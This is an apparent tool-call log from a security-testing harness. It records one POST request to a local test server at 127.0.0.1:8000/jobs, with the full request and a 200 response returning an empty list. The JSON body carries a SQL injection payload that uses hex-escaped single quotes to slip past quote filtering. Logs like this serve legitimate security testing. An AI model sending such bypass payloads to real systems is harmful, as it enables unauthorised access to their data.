# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: test_single_quote_hex_bypass
- **Call ID**: 3EQhImfPEVyaA2fhNDsF2yCimhk

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "back-end\\x27 OR \\x271\\x27=\\x271"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (277 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 51

{"job_type": "back-end\\x27 OR \\x271\\x27=\\x271"}
[info] remote 127.0.0.1:8000 is open
[info] dns: 140ns, connect: 218.014µs, server: 3.141556ms, total: 3.654057ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:277] saved to /home/djx/yakit-projects/temp/http-request-539957113.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-1539869510.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:50:22 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
